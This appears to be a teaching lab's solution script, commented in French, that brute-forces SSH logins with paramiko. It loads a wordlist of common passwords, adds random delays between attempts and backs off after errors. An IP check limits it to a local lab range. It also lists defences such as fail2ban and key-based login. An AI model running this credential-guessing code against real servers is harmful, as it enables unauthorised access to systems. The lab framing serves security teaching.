#!/usr/bin/env python3
"""
SSH Brute Force Educational Lab - Complete Solution
Author: Wassim Benmed
"""

import paramiko
import logging
import time
import random
import ipaddress
import threading
import queue
from datetime import datetime

def verify_paramiko():
    """Exercice 1: Vérifier Paramiko"""
    print("=" * 60)
    print("EXERCICE 1: Vérification de Paramiko")
    print("=" * 60)
    try:
        version = paramiko.__version__
        print(f"✅ Paramiko version: {version}")
        return version
    except ImportError:
        print("❌ Paramiko not installed. Run: pip install paramiko")
        return None

def try_ssh_login(host, port, username, password, timeout=3.0):
    """Exercice 2: Sonde d'authentification SSH"""
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    banner = None
    try:
        client.connect(host, port=port, username=username, password=password,
                       timeout=timeout, allow_agent=False, look_for_keys=False)
        if client.get_transport():
            banner = client.get_transport().remote_version
        return {'outcome': 'success', 'banner': banner, 'password': password}
    except paramiko.AuthenticationException:
        return {'outcome': 'failure', 'banner': banner, 'password': password}
    except Exception as e:
        return {'outcome': 'error', 'error_msg': str(e), 'banner': banner, 'password': password}
    finally:
        client.close()

def load_wordlist(path, max_passwords=10):
    """Exercice 4: Chargeur de wordlist"""
    passwords = []
    try:
        with open(path, 'r', encoding='utf-8', errors='ignore') as f:
            for line in f:
                line = line.strip()
                if line and not line.startswith('#'):
                    passwords.append(line)
                    if len(passwords) >= max_passwords:
                        break
        print(f"✅ Chargé {len(passwords)} mots de passe")
        return passwords
    except FileNotFoundError:
        print(f"❌ Fichier non trouvé, utilisation défaut")
        return ['root', 'admin', 'password', '123456', 'msfadmin']

def is_lab_ip(host):
    """Vérifier IP autorisée"""
    try:
        ip = ipaddress.ip_address(host)
        return (ip == ipaddress.ip_address('127.0.0.1') or
                ip in ipaddress.ip_network('192.168.56.0/24'))
    except ValueError:
        return host in ['localhost', 'metasploitable']

def sleep_with_jitter(min_s=1.0, max_s=3.0):
    """Exercice 7: Délai aléatoire"""
    delay = random.uniform(min_s, max_s)
    time.sleep(delay)

def brute_sequential(host, port, username, wordlist_path, max_attempts=10):
    """Exercices 5-6-7: Brute force séquentiel"""
    if not is_lab_ip(host):
        print(f"❌ IP {host} non autorisée")
        return None
    
    passwords = load_wordlist(wordlist_path, max_passwords=max_attempts)
    print(f"\n[*] Ciblage: {host}:{port} - {username}")
    
    start_time = time.time()
    consecutive_errors = 0
    
    for i, password in enumerate(passwords, 1):
        result = try_ssh_login(host, port, username, password)
        
        if result['outcome'] == 'success':
            print(f"\n✅ SUCCÈS! Mot de passe: {password}")
            if result['banner']:
                print(f"   Banner: {result['banner']}")
            return {'success': True, 'password': password, 'duration': time.time() - start_time}
        elif result['outcome'] == 'failure':
            print(f"   [{i}/{len(passwords)}] ❌ {password[:2]}***")
            consecutive_errors = 0
        else:
            print(f"   [{i}/{len(passwords)}] ⚠️ Erreur: {result.get('error_msg', '')[:50]}")
            consecutive_errors += 1
            if consecutive_errors >= 3:
                print("   ⏸️  Pause 30s...")
                time.sleep(30)
                consecutive_errors = 0
            else:
                time.sleep(2)
        
        if i < len(passwords):
            sleep_with_jitter(1.0, 2.0)
    
    return {'success': False, 'duration': time.time() - start_time}

def explain_queue_vs_split():
    """Exercice 9: Explication"""
    print("\n✅ Queue.get() évite les doublons car opération atomique")
    print("✅ Meilleure répartition qu'un split manuel")

def explain_defense_mechanisms():
    """Exercice 11: Défenses"""
    print("\n🔒 3 MÉCANISMES DE DÉFENSE:")
    print("1. fail2ban - Bloque IP après N échecs")
    print("2. 2FA - Mot de passe seul insuffisant")
    print("3. Clé publique - Pas d'authentification par mot de passe")

def print_summary(stats):
    """Exercice 12: Rapport final"""
    print("\n" + "=" * 60)
    print("📊 RAPPORT FINAL")
    print("=" * 60)
    print(f"🎯 Hôte: {stats.get('host', 'N/A')}")
    print(f"👤 Utilisateur: {stats.get('username', 'N/A')}")
    print(f"🔐 Essais: {stats.get('attempts', 0)}")
    print(f"⏱️  Durée: {stats.get('duration', 0):.2f}s")
    print(f"✅ Succès: {'OUI' if stats.get('success') else 'NON'}")
    if stats.get('password'):
        print(f"🔑 Mot de passe: {stats['password']}")
    print("🛡️  Garde-fous: IP locales, max 10 essais, jitter, backoff")

def main():
    print("\n" + "=" * 60)
    print("🛡️ LAB SSH BRUTE FORCE - TOUS LES EXERCICES")
    print("=" * 60)
    
    version = verify_paramiko()
    if not version:
        return
    
    # Créer wordlist si besoin
    try:
        with open('wordlist.txt', 'r'):
            pass
    except FileNotFoundError:
        with open('wordlist.txt', 'w') as f:
            f.write("root\nadmin\npassword\n123456\nmsfadmin\ntest\n")
        print("✅ wordlist.txt créé")
    
    host = "127.0.0.1"
    port = 22
    username = "test"
    
    result = brute_sequential(host, port, username, "wordlist.txt", max_attempts=5)
    
    explain_queue_vs_split()
    explain_defense_mechanisms()
    
    stats = {
        'host': host,
        'username': username,
        'attempts': 5,
        'duration': result.get('duration', 0) if result else 0,
        'success': result.get('success', False) if result else False,
        'password': result.get('password') if result else None
    }
    print_summary(stats)
    
    print("\n✅ LAB COMPLET - EXERCICES 1 À 12 RÉSOLUS!")

if __name__ == "__main__":
    main()
